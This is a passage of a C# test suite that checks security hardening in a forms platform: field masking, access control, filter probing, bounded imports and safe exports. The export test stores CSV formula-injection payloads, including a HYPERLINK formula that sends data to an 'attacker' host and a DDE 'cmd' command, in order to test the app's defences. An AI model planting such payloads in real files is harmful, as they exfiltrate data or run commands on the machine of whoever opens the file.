using System.Net.Http.Json;
using System.Text.Json.Nodes;
using Dapper;
using Microsoft.Extensions.DependencyInjection;
using Raval.Core.Access;
using Raval.Core.Auth;
using Raval.Core.Data;
using Raval.Core.Forms;
using Raval.Tests.Infrastructure;

namespace Raval.Tests.Forms;

/// <summary>Defects found by the review and end-to-end rounds: saving, masking and trimming of records.</summary>
public class FormsHardeningTests(TestApp app) : IClassFixture<TestApp>
{
    // one signed-in administrator per fixture: sign-ins are rate-limited (20 a minute) and the tests of a class share the app
    private static readonly Dictionary<TestApp, HttpClient> Admins = [];

    private async Task<HttpClient> Admin()
    {
        if (Admins.TryGetValue(app, out var signedIn)) return signedIn;
        await app.CreateUser("hard_admin", admin: true);
        return Admins[app] = await app.Login("hard_admin");
    }

    /// <summary>A new signed-in person (names are unique per test).</summary>
    private async Task<(HttpClient Client, Guid Id)> User(string name)
    {
        var id = await app.CreateUser(name);
        return (await app.Login(name), id);
    }

    [DbFact]
    public async Task SavingTheFormsDetailsWithoutASchemaKeepsTheDraft()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "meta");
        var formId = await FormsKit.Form(admin, ws, "meta-form", """{"components":[{"type":"text","key":"a","label":"الف"}]}""", publish: false);
        var before = await admin.GetJson($"/api/forms/{formId}");

        // the designer's «ذخیرهٔ مشخصات» sends title, description and kind only
        var r = await admin.PutAsJsonAsync($"/api/forms/{formId}", new { title = "درخواست مرخصی", description = "شرح فرم", kind = "form" });
        Assert.Equal(200, (int)r.StatusCode);

        var after = await admin.GetJson($"/api/forms/{formId}");
        Assert.Equal("درخواست مرخصی", after["form"]!["title"]!.GetValue<string>());
        Assert.Equal("شرح فرم", after["form"]!["description"]!.GetValue<string>());
        Assert.Equal("form", after["form"]!["kind"]!.GetValue<string>());
        Assert.Equal(before["draftRev"]!.GetValue<int>(), after["draftRev"]!.GetValue<int>());
        Assert.True(JsonNode.DeepEquals(before["draftSchema"], after["draftSchema"]));
    }

    [DbFact]
    public async Task ValidateReturnsTheDataAsTheCallerMaySeeIt()
    {
        var admin = await Admin();
        var (teller, tellerId) = await User("val_teller");
        var ws = await FormsKit.Workspace(admin, "validate");
        var formId = await FormsKit.Form(admin, ws, "customers-v", $$$"""
            {"components":[
              {"type":"text","key":"name","label":"نام","required":true},
              {"type":"nationalCode","key":"nationalCode","label":"کد ملی","sensitive":true,"mask":"last4","unique":true},
              {"type":"textarea","key":"note","label":"یادداشت","access":{"hiddenFor":[{"type":"user","id":"{{{tellerId}}}","name":"t"}]}}
            ]}
            """);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), tellerId, BuiltinLevels.ContributeLevel.Id);
        var rid = (await FormsKit.Create(admin, formId, new { name = "علی", nationalCode = "0499370899", note = "محرمانه" }))["id"]!.GetValue<string>();
        await using var c = await app.Database.Db.OpenAsync();
        // what the teller's calls audit: the server audits its own work meanwhile (the weekly chain check also runs at its first start)
        const string tellersAudits = "select count(*) from core.audit_log where actor_id = @tellerId";
        var audits = await c.ExecuteScalarAsync<long>(tellersAudits, new { tellerId });

        // an editor without ViewSensitive gets the record back masked and trimmed, as on the record page
        var check = await teller.PostJson($"/api/forms/{formId}/validate", new { recordId = rid, data = new { } });
        Assert.True(check["valid"]!.GetValue<bool>());
        Assert.Equal("••••0899", check["data"]!["nationalCode"]!.GetValue<string>());
        Assert.Null(check["data"]!["note"]);
        Assert.Equal("علی", check["data"]!["name"]!.GetValue<string>());
        Assert.DoesNotContain("0499370899", check.ToJsonString());

        // a new record: nothing is numbered, written or audited
        var fresh = await teller.PostJson($"/api/forms/{formId}/validate", new { data = new { name = "رضا", nationalCode = "0012345679" } });
        Assert.True(fresh["valid"]!.GetValue<bool>());
        Assert.Equal("••••5679", fresh["data"]!["nationalCode"]!.GetValue<string>());
        var invalid = await teller.PostJson($"/api/forms/{formId}/validate", new { data = new { nationalCode = "123" } });
        Assert.False(invalid["valid"]!.GetValue<bool>());
        Assert.Equal("«نام» لازم است.", invalid["errors"]!["name"]![0]!.GetValue<string>());
        Assert.Equal(1, await c.ExecuteScalarAsync<long>("select count(*) from forms.records where form_id = @formId", new { formId }));
        Assert.Equal(audits, await c.ExecuteScalarAsync<long>(tellersAudits, new { tellerId }));

        // a record the person cannot read is not found (no edit-permission message that reveals it)
        var (submitter, submitterId) = await User("val_submitter");
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), submitterId, BuiltinLevels.Submit.Id);
        Assert.Equal(404, await submitter.PostAsJsonAsync($"/api/forms/{formId}/validate", new { recordId = rid, data = new { } }).Status());
    }

    private static async Task<JsonNode> Data(HttpClient c, Guid formId, string rid) =>
        (await c.GetJson($"/api/forms/{formId}/records/{rid}"))["record"]!["data"]!;

    private static async Task<HttpResponseMessage> Put(HttpClient c, Guid formId, string rid, object data) =>
        await c.PutAsJsonAsync($"/api/forms/{formId}/records/{rid}", new { data });

    [DbFact]
    public async Task LockedFieldsDecideWithTheirStoredValues()
    {
        var admin = await Admin();
        var (applicant, applicantId) = await User("lock_applicant");
        var ws = await FormsKit.Workspace(admin, "locks");
        var formId = await FormsKit.Form(admin, ws, "approvals-l", $$$"""
            {"components":[
              {"type":"select","key":"decision","label":"تصمیم","options":[{"value":"approved","label":"تأیید"},{"value":"pending","label":"در انتظار"}],
               "access":{"readOnlyFor":[{"type":"user","id":"{{{applicantId}}}","name":"a"}]}},
              {"type":"currency","key":"amount","label":"مبلغ","readOnlyIf":"decision == 'approved'","validation":{"max":1000000000}},
              {"type":"text","key":"reopenReason","label":"دلیل بازگشایی","visibleIf":"decision == 'pending'"}
            ]}
            """);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), applicantId, BuiltinLevels.ContributeLevel.Id);
        var rid = (await FormsKit.Create(admin, formId, new { decision = "pending", amount = 1000 }))["id"]!.GetValue<string>();
        await Put(admin, formId, rid, new { decision = "approved" });

        // the applicant's own (ignored) value of the read-only decision does not unlock the amount or show the reason
        Assert.Equal(200, (int)(await Put(applicant, formId, rid, new { decision = "pending", amount = 5000000000000L, reopenReason = "x" })).StatusCode);
        var data = await Data(admin, formId, rid);
        Assert.Equal("approved", data["decision"]!.GetValue<string>());
        Assert.Equal(1000, data["amount"]!.GetValue<long>());
        Assert.Null(data["reopenReason"]);

        // once the designer reopens the record, the applicant may change the amount (still validated)
        await Put(admin, formId, rid, new { decision = "pending" });
        var tooMuch = await Put(applicant, formId, rid, new { amount = 5000000000000L });
        Assert.Equal(422, (int)tooMuch.StatusCode);
        Assert.Equal(200, (int)(await Put(applicant, formId, rid, new { amount = 2000, reopenReason = "اصلاح مبلغ" })).StatusCode);
        data = await Data(admin, formId, rid);
        Assert.Equal(2000, data["amount"]!.GetValue<long>());
        Assert.Equal("اصلاح مبلغ", data["reopenReason"]!.GetValue<string>());
    }

    [DbFact]
    public async Task HiddenFieldsAreWrittenOnlyByTheSystem()
    {
        var admin = await Admin();
        var (editor, editorId) = await User("hid_editor");
        var ws = await FormsKit.Workspace(admin, "hidden-fields");
        var formId = await FormsKit.Form(admin, ws, "loan-h", """
            {"components":[
              {"type":"currency","key":"amount","label":"مبلغ","required":true},
              {"type":"hidden","key":"riskTier","label":"ریسک","default":"high"},
              {"type":"grid","key":"items","label":"اقلام","components":[
                {"type":"text","key":"title","label":"شرح"},{"type":"number","key":"qty","label":"تعداد"},{"type":"hidden","key":"approvedPrice","label":"قیمت تأییدشده"}]}
            ]}
            """);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), editorId, BuiltinLevels.ContributeLevel.Id);
        var records = app.Services.GetRequiredService<IFormRecords>();
        var db = app.Services.GetRequiredService<Db>();
        var who = UserContext.For(new SessionUser(editorId, "hid_editor", "hid_editor", null, false, true, false, "t"));

        // the process engine saves a person's data with SkipPermissionCheck: that is still the person's data
        var started = await db.Tx((c, tx) => records.Save(tx, who, formId, 1, null, JsonNode.Parse("""{"amount":5000000,"riskTier":"low"}""")!.AsObject(),
            new RecordSaveOptions(ProcessInstanceId: Guid.CreateVersion7(), SkipPermissionCheck: true)));
        Assert.Equal("high", started.Data["riskTier"]!.GetValue<string>());
        // a service task (the system) may set it
        var bySystem = await db.Tx((c, tx) => records.Save(tx, UserContext.System(), formId, 1, started.RecordId,
            JsonNode.Parse("""{"riskTier":"low"}""")!.AsObject(), new RecordSaveOptions(SkipPermissionCheck: true)));
        Assert.Equal("low", bySystem.Data["riskTier"]!.GetValue<string>());

        // through the API a person neither sets hidden fields nor hidden grid cells; stored hidden cells survive their edits
        var rid = (await FormsKit.Create(admin, formId, new { amount = 1000, riskTier = "none" }))["id"]!.GetValue<string>();
        await db.Tx((c, tx) => records.Save(tx, UserContext.System(), formId, 1, Guid.Parse(rid),
            JsonNode.Parse("""{"riskTier":"low","items":[{"title":"میز","qty":2,"approvedPrice":900}]}""")!.AsObject(), new RecordSaveOptions()));
        await Put(admin, formId, rid, new { riskTier = "none", items = new object[] { new { title = "میز", qty = 3, approvedPrice = 1 }, new { title = "صندلی", qty = 1, approvedPrice = 5 } } });
        var data = await Data(admin, formId, rid);
        Assert.Equal("low", data["riskTier"]!.GetValue<string>());
        Assert.Equal(900, data["items"]![0]!["approvedPrice"]!.GetValue<long>());       // edited in place: keeps its cell
        Assert.Null(data["items"]![1]!["approvedPrice"]);                                // a new row gets none
        await Put(editor, formId, rid, new { items = new object[] { new { title = "صندلی", qty = 1, approvedPrice = 7 } } });
        data = await Data(admin, formId, rid);
        Assert.Single(data["items"]!.AsArray());
        Assert.Null(data["items"]![0]!["approvedPrice"]);                                // the deleted first row's cell did not move
    }

    [DbFact]
    public async Task MaskedGridCellsStayWithTheirRows()
    {
        var admin = await Admin();
        var (clerk, clerkId) = await User("grid_clerk");
        var ws = await FormsKit.Workspace(admin, "payees");
        var formId = await FormsKit.Form(admin, ws, "payments-g", """
            {"components":[
              {"type":"text","key":"subject","label":"موضوع"},
              {"type":"grid","key":"payees","label":"ذی‌نفعان","components":[
                {"type":"text","key":"name","label":"نام"},
                {"type":"sheba","key":"sheba","label":"شبا","sensitive":true,"mask":"all"},
                {"type":"text","key":"ref","label":"شناسه","sensitive":true,"mask":"last4"}]}
            ]}
            """);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), clerkId, BuiltinLevels.ContributeLevel.Id);
        const string ali = "IR530170000000111111111111", reza = "IR670120000000222222222222", sara = "IR820540102680020817909002";
        var rid = (await FormsKit.Create(admin, formId, new
        {
            subject = "پرداخت",
            payees = new object[] { new { name = "علی", sheba = ali, @ref = "A-1111" }, new { name = "رضا", sheba = reza, @ref = "R-2222" }, new { name = "سارا", sheba = sara, @ref = "S-3333" } },
        }))["id"]!.GetValue<string>();

        // the clerk sees masks; deleting the first row must not hand Ali's number to Reza
        var seen = (await Data(clerk, formId, rid))["payees"]!.AsArray();
        Assert.Equal("••••••", seen[1]!["sheba"]!.GetValue<string>());
        Assert.Equal("••••2222", seen[1]!["ref"]!.GetValue<string>());
        Assert.Equal(200, (int)(await Put(clerk, formId, rid, new { payees = new[] { seen[1], seen[2] } })).StatusCode);
        var rows = (await Data(admin, formId, rid))["payees"]!.AsArray();
        Assert.Equal(2, rows.Count);
        Assert.Equal(("رضا", reza, "R-2222"), (rows[0]!["name"]!.GetValue<string>(), rows[0]!["sheba"]!.GetValue<string>(), rows[0]!["ref"]!.GetValue<string>()));
        Assert.Equal(("سارا", sara, "S-3333"), (rows[1]!["name"]!.GetValue<string>(), rows[1]!["sheba"]!.GetValue<string>(), rows[1]!["ref"]!.GetValue<string>()));

        // editing a row in place keeps its masked cells; a new value typed over a mask is taken
        seen = (await Data(clerk, formId, rid))["payees"]!.AsArray();
        seen[0]!["name"] = "رضا رضایی";
        seen[1]!["ref"] = "S-4444";
        Assert.Equal(200, (int)(await Put(clerk, formId, rid, new { payees = seen })).StatusCode);
        rows = (await Data(admin, formId, rid))["payees"]!.AsArray();
        Assert.Equal(("رضا رضایی", reza), (rows[0]!["name"]!.GetValue<string>(), rows[0]!["sheba"]!.GetValue<string>()));
        Assert.Equal(("S-4444", sara), (rows[1]!["ref"]!.GetValue<string>(), rows[1]!["sheba"]!.GetValue<string>()));

        // a mask that cannot be matched to its row (a new row, or a row both moved and edited) is refused, never stored
        seen = (await Data(clerk, formId, rid))["payees"]!.AsArray();
        var copied = seen[0]!.DeepClone();
        copied["name"] = "کپی";
        var bad = await Put(clerk, formId, rid, new { payees = new[] { seen[0], seen[1], copied } });
        Assert.Equal(422, (int)bad.StatusCode);
        Assert.Contains("دوباره وارد کنید", await bad.Content.ReadAsStringAsync());
        var stale = await Put(clerk, formId, rid, new { subject = "x", payees = new[] { new { name = "تازه", sheba = "••••••", @ref = "••••9999" } } });
        Assert.Equal(422, (int)stale.StatusCode);
        rows = (await Data(admin, formId, rid))["payees"]!.AsArray();
        Assert.DoesNotContain("••", rows.ToJsonString());
    }

    private static long Total(JsonNode list) => list["total"]!.GetValue<long>();

    [DbFact]
    public async Task SensitiveGridCellsCannotBeProbedByFilters()
    {
        var admin = await Admin();
        var (reader, readerId) = await User("probe_reader");
        var ws = await FormsKit.Workspace(admin, "probe");
        var formId = await FormsKit.Form(admin, ws, "payees-p", """
            {"components":[{"type":"grid","key":"payees","label":"ذی‌نفعان","components":[
              {"type":"text","key":"name","label":"نام"},{"type":"sheba","key":"sheba","label":"شبا","sensitive":true}]}]}
            """);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), readerId, BuiltinLevels.ReadLevel.Id);
        var rid = Guid.Parse((await FormsKit.Create(admin, formId, new { payees = new[] { new { name = "علی", sheba = "IR530170000000111111111111" } } }))["id"]!.GetValue<string>());
        await using var c = await app.Database.Db.OpenAsync();
        // the text that text conditions on a grid read: its rows as JSON
        var text = (await c.ExecuteScalarAsync<string>("select array(select x::text from jsonb_array_elements(data->'payees') x)::text from forms.records where id = @rid", new { rid }))!;
        var row = (await c.ExecuteScalarAsync<string>("select (data->'payees'->0)::text from forms.records where id = @rid", new { rid }))!;
        var at = text.IndexOf("IR53", StringComparison.Ordinal);
        Assert.True(at > 0);

        JsonObject Cond(string op, JsonNode value) => new() { ["field"] = "payees", ["op"] = op, ["value"] = value };
        // a grid is no text: startsWith and endsWith never hold for an array (as in memory), so its rows' text probes
        // nothing, whoever asks
        foreach (var probe in new[] { Cond("startsWith", text[..(at + 6)]), Cond("endsWith", text[(at + 20)..]) })
        {
            Assert.Equal(0, Total(await FormsKit.List(admin, formId, new { filter = probe })));
            Assert.Equal(0, Total(await FormsKit.List(reader, formId, new { filter = probe })));
        }
        Assert.Equal(1, Total(await FormsKit.List(admin, formId, new { filter = Cond("contains", row) })));   // ViewSensitive: the whole row
        Assert.Equal(0, Total(await FormsKit.List(reader, formId, new { filter = Cond("contains", row) })));  // without it: no probing
        // the visible cells still filter: the row as the reader sees it
        Assert.Equal(1, Total(await FormsKit.List(reader, formId, new { filter = Cond("contains", new JsonObject { ["name"] = "علی" }) })));
    }

    private static byte[] Xlsx(Action<ClosedXML.Excel.IXLWorksheet> fill)
    {
        using var wb = new ClosedXML.Excel.XLWorkbook();
        fill(wb.Worksheets.Add("داده"));
        using var ms = new MemoryStream();
        wb.SaveAs(ms);
        return ms.ToArray();
    }

    [DbFact]
    public async Task ImportFilesAreReadWithinBounds()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "bounded-import");
        var formId = await FormsKit.Form(admin, ws, "people-i", """{"components":[{"type":"text","key":"name","label":"نام","required":true}]}""");
        async Task<HttpResponseMessage> Preview(string name, byte[] bytes, string type) =>
            await admin.PostAsJsonAsync($"/api/forms/{formId}/import/preview", new { blobId = await FormsKit.Upload(admin, name, bytes, type) });
        const string xlsxType = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";

        // a sparse sheet (a cell in the last row) is read by its cells, not by its range
        var watch = System.Diagnostics.Stopwatch.StartNew();
        var sparse = await (await Preview("sparse.xlsx", Xlsx(s => { s.Cell("A1").Value = "نام"; s.Cell("A1048576").Value = "علی"; }), xlsxType)).Json();
        Assert.Equal(1, sparse["rowCount"]!.GetValue<int>());
        Assert.Equal("علی", sparse["sample"]![0]![0]!.GetValue<string>());
        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(20), watch.Elapsed.ToString());

        // a cell in the last column is refused up front (it would make every row 16,384 columns wide)
        var wide = await Preview("wide.xlsx", Xlsx(s => { s.Cell("A1").Value = "نام"; s.Cell("XFD1").Value = "x"; s.Cell("XFD1048576").Value = "y"; }), xlsxType);
        Assert.Equal(400, (int)wide.StatusCode);
        Assert.Contains("ستون", await wide.Content.ReadAsStringAsync());

        // CSV is read only up to the row limit, then refused
        var csv = new System.Text.StringBuilder("نام\n");
        for (var i = 0; i < 6000; i++) csv.Append("شخص ").Append(i).Append('\n');
        var many = await Preview("many.csv", System.Text.Encoding.UTF8.GetBytes(csv.ToString()), "text/csv");
        Assert.Equal(400, (int)many.StatusCode);
        Assert.Contains("۵٬۰۰۰", await many.Content.ReadAsStringAsync());
        // quoted fields keep delimiters, quotes and line breaks
        var quoted = await (await Preview("quoted.csv", System.Text.Encoding.UTF8.GetBytes("﻿نام;شرح\r\n\"علی; رضا\";\"خط \"\"یک\"\"\nخط دو\"\r\n"), "text/csv")).Json();
        Assert.Equal(["نام", "شرح"], quoted["headers"]!.AsArray().Select(h => h!.GetValue<string>()));
        Assert.Equal("علی; رضا", quoted["sample"]![0]![0]!.GetValue<string>());
        Assert.Equal("خط \"یک\"\nخط دو", quoted["sample"]![0]![1]!.GetValue<string>());
    }

    [DbFact]
    public async Task SingleValueFieldsRefuseListsAndObjects()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "one-value");
        var formId = await FormsKit.Form(admin, ws, "customers-o", """
            {"components":[
              {"type":"nationalCode","key":"nationalCode","label":"کد ملی","unique":true},
              {"type":"user","key":"officer","label":"کارشناس"},
              {"type":"file","key":"doc","label":"مدرک"}
            ]}
            """);
        await FormsKit.Create(admin, formId, new { nationalCode = "0499370899" });
        // a one-element list in a unique field passed as the same code, twice, and skipped the unique check
        var listed = await FormsKit.TryCreate(admin, formId, new { nationalCode = new[] { "0499370899" } });
        Assert.Equal(422, (int)listed.StatusCode);
        Assert.Contains("کد ملی درست نیست", await listed.Content.ReadAsStringAsync());
        // one person or one file is an object, not a list
        var me = (await admin.GetJson("/api/auth/me"))["user"]!["id"]!.GetValue<string>();
        Assert.Equal(422, (int)(await FormsKit.TryCreate(admin, formId, new { officer = new[] { new { type = "user", id = me } } })).StatusCode);
        var blob = await FormsKit.Upload(admin, "a.pdf", System.Text.Encoding.UTF8.GetBytes("%PDF-1.4 a"), "application/pdf");
        Assert.Equal(422, (int)(await FormsKit.TryCreate(admin, formId, new { doc = new[] { new { id = blob }, new { id = blob } } })).StatusCode);
        Assert.Equal(200, (int)(await FormsKit.TryCreate(admin, formId, new { officer = new { type = "user", id = me }, doc = new { id = blob } })).StatusCode);
    }

    [DbFact]
    public async Task LookupOptionsDoNotProbeSensitiveFieldsOfTheSource()
    {
        var admin = await Admin();
        var (designer, designerId) = await User("lookup_designer");
        var ws = await FormsKit.Workspace(admin, "lookups-s");
        var customers = await FormsKit.Form(admin, ws, "customers-s", """
            {"components":[{"type":"text","key":"name","label":"نام"},{"type":"nationalCode","key":"nationalCode","label":"کد ملی","sensitive":true}]}
            """);
        await FormsKit.Create(admin, customers, new { name = "علی", nationalCode = "0012345679" });
        await FormsKit.Create(admin, customers, new { name = "رضا", nationalCode = "0499370899" });
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, customers), designerId, BuiltinLevels.ReadLevel.Id);
        // the designer's own form, whose draft points a select at the customers, filtered by their national code
        var mine = await FormsKit.Form(admin, ws, "probe-s", """{"components":[{"type":"text","key":"t","label":"t"}]}""");
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, mine), designerId, BuiltinLevels.Design.Id);
        var draft = JsonNode.Parse("""
            {"components":[
              {"type":"select","key":"probe","label":"کاوش","optionsSource":{"formKey":"customers-s","valueField":"$id","labelField":"name",
                 "filter":{"field":"nationalCode","op":"startsWith","value":"0012"}}},
              {"type":"text","key":"code","label":"کد"},
              {"type":"select","key":"exact","label":"دقیق","optionsSource":{"formKey":"customers-s","valueField":"$id","labelField":"name",
                 "dependsOn":{"field":"code","targetField":"nationalCode"}}}
            ]}
            """);
        var rev = (await designer.GetJson($"/api/forms/{mine}"))["draftRev"]!.GetValue<int>();
        await designer.PutJson($"/api/forms/{mine}", new { schema = draft, rev });
        string[] Labels(JsonNode list) => list.AsArray().Select(o => o!["label"]!.GetValue<string>()).ToArray();

        // the person with ViewSensitive gets the filtered options; the designer without it gets nothing out of the sensitive field
        Assert.Equal(["علی"], Labels(await admin.GetJson($"/api/forms/{mine}/options/probe?version=draft")));
        Assert.Empty(Labels(await designer.GetJson($"/api/forms/{mine}/options/probe?version=draft")));
        Assert.Equal(["رضا"], Labels(await admin.GetJson($"/api/forms/{mine}/options/exact?version=draft&depends=0499370899")));
        Assert.Equal(404, await designer.GetAsync($"/api/forms/{mine}/options/exact?version=draft&depends=0499370899").Status());

        // and such a source does not pass the linter
        var publish = await admin.PostAsJsonAsync($"/api/forms/{mine}/publish", new { });
        Assert.Equal(422, (int)publish.StatusCode);
        Assert.Contains("حساس", await publish.Content.ReadAsStringAsync());
    }

    [DbFact]
    public async Task ExportsAreSafeToOpen()
    {
        var admin = await Admin();
        var ws = await FormsKit.Workspace(admin, "exports-safe");
        var formId = await FormsKit.Form(admin, ws, "notes-e", """
            {"components":[{"type":"text","key":"title","label":"عنوان"},{"type":"textarea","key":"body","label":"متن"},{"type":"number","key":"n","label":"عدد"}]}
            """);
        const string payload = "=HYPERLINK(\"http://attacker/?d=\"&C2,\"جزئیات\")";
        await FormsKit.Create(admin, formId, new { title = payload, body = "+cmd|' /C calc'!A0", n = -5 });
        await FormsKit.Create(admin, formId, new { title = "@SUM(1)", body = new string('ب', 40_000), n = 7 });

        // CSV: cells that a spreadsheet would run as formulas are written as text; numbers stay numbers
        var csv = System.Text.Encoding.UTF8.GetString(await (await admin.GetAsync($"/api/forms/{formId}/export?format=csv")).Content.ReadAsByteArrayAsync());
        Assert.Contains("\"'=HYPERLINK(\"\"http://attacker/?d=\"\"&C2,\"\"جزئیات\"\")\"", csv);
        Assert.Contains("'+cmd|' /C calc'!A0", csv);
        Assert.Contains("'@SUM(1)", csv);
        Assert.Contains(",-5", csv);
        Assert.DoesNotContain(",=", csv);

        // XLSX: a value longer than a cell can hold no longer fails the whole export
        var xlsx = await admin.GetAsync($"/api/forms/{formId}/export");
        Assert.Equal(200, (int)xlsx.StatusCode);
        using var wb = new ClosedXML.Excel.XLWorkbook(new MemoryStream(await xlsx.Content.ReadAsByteArrayAsync()));
        var longest = wb.Worksheets.First().CellsUsed().Max(c => c.GetString().Length);
        Assert.Equal(32_767, longest);
    }

    [DbFact]
    public async Task ListsMaskRecordsWithUniquePermissionsByTheirOwnAcl()
    {
        var admin = await Admin();
        var (officer, officerId) = await User("vip_officer");
        var ws = await FormsKit.Workspace(admin, "vip");
        var formId = await FormsKit.Form(admin, ws, "vip-accounts", """
            {"components":[{"type":"text","key":"name","label":"نام"},{"type":"nationalCode","key":"nationalCode","label":"کد ملی","sensitive":true,"mask":"last4"}]}
            """);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), officerId, BuiltinLevels.FullControl.Id);
        await FormsKit.Create(admin, formId, new { name = "عادی", nationalCode = "0499370899" });
        var vip = (await FormsKit.Create(admin, formId, new { name = "ویژه", nationalCode = "0012345679" }))["id"]!.GetValue<string>();
        // the VIP record gets its own permissions: the officer may only read it (no ViewSensitive there)
        var sid = (await admin.PostJson($"/api/forms/{formId}/records/{vip}/securable", new { }))["securableId"]!.GetValue<string>();
        await admin.PostJson($"/api/securables/{sid}/inheritance", new { action = "break", copy = false });
        await FormsKit.Grant(admin, Guid.Parse(sid), officerId, BuiltinLevels.ReadLevel.Id);

        Assert.Equal("••••5679", (await Data(officer, formId, vip))["nationalCode"]!.GetValue<string>());
        var items = (await FormsKit.List(officer, formId))["items"]!.AsArray();
        Assert.Equal("••••5679", items.Single(i => i!["id"]!.GetValue<string>() == vip)!["data"]!["nationalCode"]!.GetValue<string>());
        Assert.Equal("0499370899", items.Single(i => i!["id"]!.GetValue<string>() != vip)!["data"]!["nationalCode"]!.GetValue<string>());
        var csv = System.Text.Encoding.UTF8.GetString(await (await officer.GetAsync($"/api/forms/{formId}/export?format=csv")).Content.ReadAsByteArrayAsync());
        Assert.DoesNotContain("0012345679", csv);
        Assert.Contains("0499370899", csv);
        // filters, sorts and groups on the sensitive field only see records whose values the officer may read
        Assert.Equal(0, Total(await FormsKit.List(officer, formId, new { filter = JsonNode.Parse("""{"field":"nationalCode","op":"eq","value":"0012345679"}""") })));
        Assert.Equal(1, Total(await FormsKit.List(officer, formId, new { filter = JsonNode.Parse("""{"field":"nationalCode","op":"eq","value":"0499370899"}""") })));
        Assert.DoesNotContain("0012345679", (await FormsKit.List(officer, formId, new { groupBy = "nationalCode" })).ToJsonString());
        Assert.Equal(2, Total(await FormsKit.List(officer, formId)));
    }

    [DbFact]
    public async Task RestrictionsOfANewerVersionApplyToOlderRecords()
    {
        var admin = await Admin();
        var (teller, tellerId) = await User("ver_teller");
        var ws = await FormsKit.Workspace(admin, "versions-r");
        const string v1 = """
            {"components":[{"type":"text","key":"name","label":"نام"},{"type":"nationalCode","key":"nationalCode","label":"کد ملی"},
              {"type":"number","key":"salary","label":"حقوق"}],
             "settings":{"titleTemplate":"{{name}} - {{nationalCode}}"}}
            """;
        var formId = await FormsKit.Form(admin, ws, "staff-r", v1);
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), tellerId, BuiltinLevels.ContributeLevel.Id);
        var rid = (await FormsKit.Create(admin, formId, new { name = "علی", nationalCode = "0499370899", salary = 100 }))["id"]!.GetValue<string>();
        Assert.Equal(1, Total(await FormsKit.List(teller, formId, new { q = "0499370899" })));

        // version 2 hides the salary from the teller and makes the national code sensitive
        var v2 = JsonNode.Parse(v1)!.AsObject();
        var fields = v2["components"]!.AsArray();
        fields[1]!["sensitive"] = true;
        fields[2]!["access"] = JsonNode.Parse($$"""{"hiddenFor":[{"type":"user","id":"{{tellerId}}","name":"t"}]}""");
        var rev = (await admin.GetJson($"/api/forms/{formId}"))["draftRev"]!.GetValue<int>();
        await admin.PutJson($"/api/forms/{formId}", new { schema = v2, rev });
        await admin.PostJson($"/api/forms/{formId}/publish", new { });
        await FormsKit.WaitJobs(app, "forms.retitle");

        var view = await teller.GetJson($"/api/forms/{formId}/records/{rid}");
        Assert.Equal(1, view["record"]!["formVersion"]!.GetValue<int>());
        Assert.Null(view["record"]!["data"]!["salary"]);
        Assert.Equal("hidden", view["fieldAccess"]!["salary"]!.GetValue<string>());
        Assert.Equal("علی - ••••0899", view["record"]!["title"]!.GetValue<string>());
        var listed = (await FormsKit.List(teller, formId))["items"]![0]!;
        Assert.Null(listed["data"]!["salary"]);
        Assert.DoesNotContain("0499370899", listed.ToJsonString());
        Assert.Equal(0, Total(await FormsKit.List(teller, formId, new { q = "0499370899" })));
        // nor can the teller change it
        await Put(teller, formId, rid, new { salary = 5, name = "علی" });
        Assert.Equal(100, (await Data(admin, formId, rid))["salary"]!.GetValue<long>());
        var history = (await teller.GetJson($"/api/forms/{formId}/records/{rid}/history")).AsArray();
        Assert.All(history, h => Assert.Null(h!["changes"]!["salary"]));
    }

    [DbFact]
    public async Task MasksOfFieldsMadeSensitiveLaterComeBackUnchanged()
    {
        var admin = await Admin();
        var (clerk, clerkId) = await User("later_clerk");
        var ws = await FormsKit.Workspace(admin, "later-s");
        string Schema(bool sensitive) => $$"""
            {"components":[{"type":"text","key":"note","label":"یادداشت"},
              {"type":"text","key":"account","label":"حساب","unique":true,"sensitive":{{(sensitive ? "true" : "false")}}}]}
            """;
        var formId = await FormsKit.Form(admin, ws, "later-accounts", Schema(sensitive: false));
        await FormsKit.Grant(admin, await FormsKit.SecurableOf(admin, formId), clerkId, BuiltinLevels.ContributeLevel.Id);
        var rid = (await FormsKit.Create(admin, formId, new { note = "نخست", account = "AB-123456" }))["id"]!.GetValue<string>();
        await FormsKit.Create(admin, formId, new { note = "دیگری", account = "CD-777777" });
        var rev = (await admin.GetJson($"/api/forms/{formId}"))["draftRev"]!.GetValue<int>();
        await admin.PutJson($"/api/forms/{formId}", new { schema = JsonNode.Parse(Schema(sensitive: true)), rev });
        await admin.PostJson($"/api/forms/{formId}/publish", new { });

        // the version 1 record shows the account masked; saved back as seen, the mask means "unchanged"
        var seen = await Data(clerk, formId, rid);
        Assert.Equal("••••3456", seen["account"]!.GetValue<string>());
        // nor does a check on it tell whether another record holds a value of that masked field
        var check = await clerk.PostJson($"/api/forms/{formId}/validate", new { recordId = rid, data = new { note = "دوم", account = "CD-777777" } });
        Assert.True(check["valid"]!.GetValue<bool>(), check.ToJsonString());
        Assert.Equal(200, (int)(await Put(clerk, formId, rid, new { note = "دوم", account = seen["account"]!.GetValue<string>() })).StatusCode);
        var stored = await Data(admin, formId, rid);
        Assert.Equal("AB-123456", stored["account"]!.GetValue<string>());
        Assert.Equal("دوم", stored["note"]!.GetValue<string>());
        // a mask that is not this record's is never stored as the value
        var other = await Put(clerk, formId, rid, new { note = "سوم", account = "••••9999" });
        Assert.Equal(422, (int)other.StatusCode);
        Assert.Equal("AB-123456", (await Data(admin, formId, rid))["account"]!.GetValue<string>());
    }

    [DbFact]
    public async Task GridCellsMadeSensitiveLaterAreMaskedOnOlderRecords()
    {
        var admin = await Admin();
        var (clerk, clerkId) = await User("later_grid_clerk");
